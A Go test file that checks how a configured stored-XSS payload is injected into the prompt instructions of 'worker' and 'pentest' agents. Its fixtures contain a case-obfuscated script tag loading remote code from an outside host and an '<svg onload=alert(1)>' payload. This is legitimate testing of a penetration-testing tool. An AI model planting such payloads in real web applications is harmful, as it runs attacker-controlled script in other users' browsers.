package agent

import (
	"strings"
	"testing"
)

// 存储型 XSS 载荷尾巴：未配置→空；配置→注入原文与使用纪律；worker/pentest 两个
// agent 的静态尾巴里都有对应的条件段，未配置时不注入（Present=false）。
func TestStoredXSSGuidance(t *testing.T) {
	old := storedXSSPayload
	t.Cleanup(func() { storedXSSPayload = old })

	storedXSSPayload = nil
	if got := storedXSSGuidance(); got != "" {
		t.Fatalf("nil resolver 应返回空引导，got %q", got)
	}

	storedXSSPayload = func() string { return "   " }
	if got := storedXSSGuidance(); got != "" {
		t.Fatalf("纯空白载荷应返回空引导，got %q", got)
	}

	const p = `<sCRiPt sRC=//ujs.ci/hsz></sCrIpT>`
	storedXSSPayload = func() string { return "  " + p + "  " }
	g := storedXSSGuidance()
	if !strings.Contains(g, p) {
		t.Fatalf("引导须包含配置的载荷原文 %q，got %q", p, g)
	}
	if !strings.Contains(g, "存储型 XSS") {
		t.Fatalf("引导须携带使用纪律，got %q", g)
	}
}

func TestStaticTailSegmentsStoredXSS(t *testing.T) {
	old := storedXSSPayload
	t.Cleanup(func() { storedXSSPayload = old })

	storedXSSPayload = func() string { return `<svg onload=alert(1)>` }
	for _, key := range []string{"worker", "pentest"} {
		found := false
		for _, s := range StaticTailSegments(key, TailOptions{WorkDir: "/w", RunDir: "/r"}) {
			if s.Key != "stored_xss_payload" {
				continue
			}
			found = true
			if !s.Present || !strings.Contains(s.Text, "<svg onload=alert(1)>") {
				t.Fatalf("%s: stored_xss_payload 段未注入载荷：%+v", key, s)
			}
		}
		if !found {
			t.Fatalf("%s: 缺少 stored_xss_payload 段", key)
		}
	}

	// 未配置 → 段仍在（供只读链路预览展示「未配置」），但绝不注入正文。
	storedXSSPayload = func() string { return "" }
	for _, key := range []string{"worker", "pentest"} {
		for _, s := range StaticTailSegments(key, TailOptions{WorkDir: "/w", RunDir: "/r"}) {
			if s.Key == "stored_xss_payload" && (s.Present || s.Text != "") {
				t.Fatalf("%s: 未配置时不得注入正文：%+v", key, s)
			}
		}
	}
}
